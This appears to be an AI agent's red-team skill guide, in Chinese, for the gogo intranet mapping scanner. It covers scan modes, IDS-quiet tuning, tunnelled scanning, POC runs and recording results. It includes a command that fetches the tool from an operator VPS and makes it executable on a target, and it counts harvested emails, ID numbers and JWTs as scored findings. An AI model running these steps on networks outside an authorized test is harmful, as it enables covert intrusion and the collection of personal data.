---
name: gogo-intranet
description: 内网测绘引擎 gogo v2.15.0：三档智能模式把 /16 以上的大段切片来探，指纹分主动与被动两路，顺手从响应里抠出 title/cert/JWT 与邮箱、身份证，POC 走 neutron 内核，发包量压得住
whenToUse: 人已经在内网，眼前是一整片 /16 或 /12；要把面铺开而不是逐点啃，指纹与关键信息都要，还不想让流量设备盯上
role: internal
enabled: true
---

# gogo：先把内网这张地图铺出来

<!-- forge:card -->
> **需要什么**：授权范围内的一段网段（或一份 ip 清单），外加一条能通进内网的路
> **主要动作**：探路 → 定模式与端口预设 → 铺面并落 `.dat` → 对存活段补全端口与主动指纹 → 定向跑 POC
> **怎么算成**：资产表出现新增条目，且这些条目和 fscan 那边打出来的结果能一条条对上
> **失败回退**：超时就砍并发或按段分片；两边结果打架时以手工复验的那条为准
> **平台**：Windows 原生能跑；标了 Linux 段的命令（`/usr/bin`、`/root`、`DISPLAY=` 这几类）只在 WSL 里成立

## 先判断：这活到底该不该交给 gogo

界线其实只有一条：gogo 干的是**测绘**，不是**打点**。要口令、要命中高危漏洞、要把某个服务打通，那是 fscan 的活；反过来，面前横着一整片 /16、想知道的只是"哪些机器活着、各自是什么"，这时候拿爆破器上去，等于用噪声换一张本来能安静画出来的图。

合适直接上手的情形：

- 刚进内网，只知道大概网段，连存活有几台都没底；
- 需要指纹和业务信息（页面标题、证书、框架）来挑哪台值得先打；
- 环境里有监控，发包量得算着用；
- 想要一份能反复复用的中间结果（`.dat`），换个工具接着往下挖。

别在 gogo 上耗时间的情形：只想试几个弱口令、手上就三两台已确认主机、或者要跑整套 nuclei 模板（那是 `nuclei-scan` 的事）。另外，如果到内网的通路还没建起来，先去把隧道搞定（见末节"走隧道测绘"）——gogo 自己没有腿。

## 两个工具怎么分工

记一句就够：**gogo 负责铺面，fscan 负责把面上的点打穿。**

- 强项那一头：大网段测绘、指纹、信息提取、发包量可控，是 gogo 的长处；弱口令爆破、未授权访问、高危漏洞与直接利用，是 fscan 的长处。
- 噪声那一头：gogo 默认安静，`--opsec` 一开、线程与超时都能调；fscan 上去就是 600 线程、爆破与 POC 全开的组合。
- 产物那一头：gogo 落 `.dat`（deflate JSON Lines），另有一套格式化输出；fscan 走 txt/json/csv。
- 各自的典型开场：gogo 是 `gogo -m ss --ping -p top2,win,db --af -i 10.0.0.0/8`；fscan 是 `fscan -h 10.0.0.0/24 -nobr -nopoc`。

## 手上有什么

| 对象 | 位置 |
| --- | --- |
| 主文件（当前平台就用它） | `$DSH_HOME/redteam/toolkit/gogo/gogo` |
| Windows 版 | `$DSH_HOME/redteam/toolkit/gogo/gogo_windows_amd64.exe` |
| ARM 版 | `$DSH_HOME/redteam/toolkit/gogo/gogo_linux_arm64` |
| VPS 载荷目录（属 `vps-reverse-shell`） | `http://<你的VPS_IP>:9100/gogo` |
| 官方文档 | https://chainreactors.github.io/wiki/gogo/ |
| 模板仓库 | https://github.com/chainreactors/templates |

版本 v2.15.0，单文件 4.3MB，指纹库里自带 3138 条。要拿到跳板机或目标上跑，先拉过去再给执行位：

```bash
curl -o gogo http://<你的VPS_IP>:9100/gogo && chmod +x gogo
```

安装脚本里没有 gogo，得自己把它放进主文件路径；Windows 与 ARM 那两个文件同样要自己补——当前平台上只用表里第一行那个主文件。

它不依赖任何外部东西：静态编译的单文件，指纹与提取规则全编在里面，老到 Windows 2003 也能直接跑，**不需要**额外配置文件。

## 它凭什么适合内网

设计上就三条：**并发压得高、噪声压得低、参数什么都能改**。链式反应出品，专给红队内网场景做的。几个特点值得记住——最小发包原则（能不发的包就不发）、主动与被动两套指纹、关键信息提取、POC 引擎（内核叫 neutron，兼容 nuclei 模板），另外还支持 DSL/workflow 自定义流程。

## 端口：先挑预设，再决定要不要手写

端口预设是这工具最省事的地方。先用 `gogo -P port` 把全部 tag 和它们对应的端口打出来看一眼：

```bash
gogo -P port
```

常用 tag 的用途——`top1` 只有 80,443,8080 三个；`top2` 是数百个常见 Web 与服务端口的合集，日常主力；`top3` 再往上加一层；`common` 收的是内网里常见的那批；`win` 专给 Windows 主机（135,137,445,3389,winrm,oxid）；`db`、`http`、`docker`、`oracle`、`smb` 各按协议聚一类；`all` 是全集。

四种写法都成立：

| 想怎么给 | 怎么写 |
| --- | --- |
| 几个 tag 拼起来 | `-p top2,win,db`，逗号任意组合 |
| 一个区间 | `-p 1-1000` |
| 全端口 | `-p -`，等于 1-65535，慎用（见纪律） |
| 精确几个端口 | `-p 6379,mysql,12345` |

## 模式：面越大，越要先探点

模式决定它在网段里怎么撒包，选错了时间就全花在没人的地址上：

- **default**（不加 `-m`）：单 IP 或 /24 以内的小段；
- **smart**（`-m s`）：/24 到 /16 之间，先拿 AB 段做探测、再靠启发式往外发散；
- **supersmart**（`-m ss`）：/16 以上，先探点、筛出有东西的网段再往下走；
- **sc**（`-m sc`）：段已经确定了，只想要更细的端口覆盖。

```bash
./gogo -i 192.168.1.0/24 -m s --ping --af -p top2,win,db
./gogo --af -m ss --ping -p top2,win,db -i 10.0.0.0/8
```

## workflow：把一整套命令存成预设

不想每次现拼参数，就用现成流程：

```bash
gogo -P workflow     # 先看有哪些
gogo -w 10           # 10.0.0.0/8 的 supersmart 全流程，端口取 all
gogo -w 172          # 对应 172.16.0.0/12
gogo -w 192          # 对应 192.168.0.0/16
gogo -w interc       # 内网常见 C 段，10/172/192 三段一起扫
gogo -w 10 -i 11.0.0.0/8 -p top2   # 命令行给的参数会盖掉 workflow 里的
```

## 参数速查（照 v2.15.0 的 `-h`）

铁律先放前面：**多字符的长参数必须是双横线**——`--ipp`、`--sp`、`--ef`、`--af` 这样写才对，写成 `-af` 会直接报错；单横线只留给 `-i/-p/-m/-t/-d/-e/-v/-w/-F/-l/-L/-j` 这类单字符参数。

**输入**

| 参数 | 作用 |
| --- | --- |
| `-i/--ip` | 目标，多个逗号隔开，例如 `192.168.1.1/24,172.16.1.1/24` |
| `--exclude` / `--exclude-file` | 排除网段 / 排除文件，例如 `10.0.0.1/24` |
| `-l <file>` / `-L` | 目标列表文件 / 从 stdin 读目标 |
| `-j <file>` / `-J` | 复用上次的 `.dat` 或 ip:port 清单继续深挖 / 同一件事但从 stdin 读 |

**输出**

| 参数 | 作用 |
| --- | --- |
| `-f <file>` / `--path` | 输出文件名 / 输出目录 |
| `-o <fmt>` / `-O <fmt>` | 控制台输出格式 / 文件输出格式（默认 jsonlines） |
| `--af` | 自动命名输出文件，产物是 `.dat`，deflate 过的 JSON Lines |
| `--hf` | 自动命名隐藏文件 |
| `-C` / `--tee` | 关掉压缩 / 控制台同步留一份 |
| `-q/--quiet` | 日志关掉只留结果（接别的工具时必加） |
| `-F <file>` | 把已有的 `.dat` 格式化出来 |
| `--filter` / `--output-filter` / `--scan-filter` | 历史过滤 / 实时过滤 / 提前停止 |

**智能扫描**

| 参数 | 作用 |
| --- | --- |
| `-m/--mod` | default / s / ss / sc 四选一 |
| `--ping` | 先 ICMP 过一遍，大网段必须开 |
| `-n/--no` | 只跑智能扫描，不再进后面的默认扫描 |
| `--sp` | smart 模式的端口探针（默认 80，ss 模式下默认换成 icmp） |
| `--ipp` | AB 段 IP 探针（默认 1,254） |

**性能与隐蔽**

| 参数 | 作用 |
| --- | --- |
| `-t/--thread <n>` | 并发数；Linux 默认 4000，内网里压到 200~1000 |
| `-d/--timeout <秒>` | 超时，默认 2 |
| `-D/--ssl-timeout` | SSL 超时 |
| `--opsec` | 低噪声模式，敏感环境打开 |
| `-s/--spray` / `--no-spray` | 端口优先喷洒（端口数过 500 自动开）/ 强行关掉 |

**指纹与提取**

| 参数 | 作用 |
| --- | --- |
| `-v/--verbose` | 主动指纹识别；不加就只有被动指纹，信息少一些但更安静 |
| `--ff <file>` | 换成自己的指纹库 |
| `--extract "<regex>"` | 自己写提取正则 |
| `gogo -P extract` | 列出内置提取规则（jwt / mail / idcard / phone / ip 等） |

**漏洞（neutron 内核）**

| 参数 | 作用 |
| --- | --- |
| `-e/--exploit` | 打开 POC 扫描；与 `-v` 连写就是 `-ev` |
| `-E <name>` / `--ef <file>` | 指定模板名 / 指定模板文件 |
| `--payload <s>` / `--attack-type` | 指定 payload / sniper、clusterbomb、pitchfork 三选一 |

**代理**

```bash
--proxy socks5://127.0.0.1:11111    # 现场验证可用；背后是 suo5 或 ssh -D 的隧道
```

## 标准作业流程

顺序有讲究：先摸拓扑，再铺面，再读结果，最后才深挖。倒过来做，就是用额外的噪声换重复劳动。

**第 0 步 · 探路。** 内网拓扑常常就在这几条命令里，扫之前先看一眼，能省掉一大半扫描量：

```bash
ip a; ip route; arp -a; cat /etc/hosts /etc/resolv.conf
```

**第 1 步 · 大网段铺面。** 安静地先探活，结果直接落文件：

```bash
./gogo -i 10.0.0.0/16 --af -m ss --ping -t 500 -d 3 -p top2,win,db
```

**第 2 步 · 把结果读成人能看的。** 对着上一步落下的文件名格式化一份：

```bash
./gogo -F ./.10.0.0.0_16_top2_win_db_ss_dat
```

**第 3 步 · 对存活段上全端口加主动指纹。** 只有第 1 步筛出来的段才值得这么干：

```bash
./gogo -i 10.0.1.0/24 --af -p - -v -t 1000 -d 3
```

**第 4 步 · 定向跑 POC。** 只对已经确认指纹的目标动手：

```bash
./gogo -p top2 -ev -E <模板名> -i 10.0.1.5,10.0.1.9
```

**第 5 步 · 接着上一步的结果深挖。** 不重扫，直接复用那份 `.dat`：

```bash
./gogo -p 1-65535 -v -e -j ./step1.dat
```

### 走隧道测绘

内网渗透最常见的走法：隧道先起来（`suo5-tunnel` 给的 socks5，或 `vps-reverse-shell` 里的 `ssh -D`），再把 gogo 的流量从 `--proxy` 灌进去。

```bash
./gogo -i 10.0.0.0/16 --proxy socks5://127.0.0.1:1080 --af -m ss --ping -p top2,win,db -t 300 -d 5 -q
```

现场验证过：`gogo --proxy socks5://` 是真把包送进隧道的——从 VPS 出去时扫到的其实是 VPS 自己的 SSH 指纹，这个特征正好可以拿来当对照。

隧道场景里并发要砍到 300 以内、超时提到 5。带宽就是天花板，超时给得太紧，会把"慢"读成"不通"。

## 结果落库（不做这步等于白扫）

`.dat` 是压缩过的 JSON Lines，先格式化再解析：

```bash
./gogo -F ./result.dat -o json -f result.json
python3 tools/parse.py result.json
```

结构上顶层是 `{config, ip, data:[...]}`，`data` 里每条的字段形如 ip/port/protocol/status/frameworks/title/timing。想自己拼解析也一样：

```python
import json
hits = json.load(open('result.json', encoding='utf-8')).get('data', [])
for h in hits:
    fw = ','.join(list((h.get('frameworks') or {}).keys()))
    print(h.get('ip'), h.get('port'), h.get('protocol'), fw, h.get('title'))
```

单条长这个样子：

```json
{"ip":"10.0.0.5","port":"22","protocol":"tcp","status":"open",
 "frameworks":{"ssh":{"name":"ssh","attributes":{"version":"10.3p1"}}},
 "title":"SSH-2.0-OpenS","timing":26}
```

入库这几条与 fscan 那边是同一套纪律：

```
forge_target_add   { engagement, ip, port, service, title, source: "gogo", tags: [...] }
forge_web_list      # URL 与标题随后交给 web 指纹技能补
forge_finding_add  { engagement, target, name, severity, evidence_ref }   # 必须配证据
```

框架与指纹要落进 `asset` 的 `fingerprint` 字段，只留在终端滚屏上等于没采。提取出来的邮箱、身份证、JWT 属于「大量敏感信息」得分点，用 `forge_finding_add` 配 `forge_scoreboard_hit` 一起记，证据文件放 `runs/`。

## 排障

- **参数报错** —— 先把长参数改成双横线（`--af`，不是 `-af`）；`-P` 只认 port/workflow/neutron/extract 四个值，别的直接顶回来。
- **找不到结果文件** —— `--af` 默认写在二进制同目录，要换位置就显式加 `--path`。
- **大网段几乎没结果** —— `--ping` 会把禁 ping 的主机一起漏掉；去掉它，或用 `--ipp` 调探针地址。
- **扫得太慢** —— 并发提上去、超时降下来；`-p` 换成 `top1` 或 `top2`；大网段老老实实用 `-m ss`。
- **怕被 IDS 抓住** —— `--opsec` 开上，`-t 200`、`-d 3`；`-e` 别开；`-p -` 别用。
- **隧道里一片超时** —— 降 `-t`、升 `-d`，隧道带宽就是瓶颈。
- **只想看结果不看日志** —— `-q`，接别的工具时基本必加。

## 和别的技能怎么分工

- `fscan-intranet`：面铺完之后，爆破、未授权与利用交给它；
- `suo5-tunnel`：WebShell 转 SOCKS5，gogo 的 `--proxy` 从这里接；
- `vps-reverse-shell`：隧道与载荷投递，9100 那个载荷目录也在它名下；
- `web-fingerprint` / `asset-correlation`：把 gogo 的产物继续关联成资产图谱。

## 纪律

1. **范围先行。** 授权外的网段用 `--exclude` 或 `--exclude-file` 剔掉，办公网和云元数据段千万别顺手带进扫描面。
2. **先探路再动手。** `ip a; ip route; arp -a; cat /etc/hosts` 这几条经常能省掉一半工作量。
3. **OPSEC 按环境调。** 敏感环境开 `--opsec`，线程压到 `-t 200~500`，超时 `-d 3`；大网段一律先 `--ping` 过滤。
4. **大网段禁用 `-p -`。** 全端口扫大段是自杀式发包；先 `top2`，等确认存活了再对那几台上全端口。
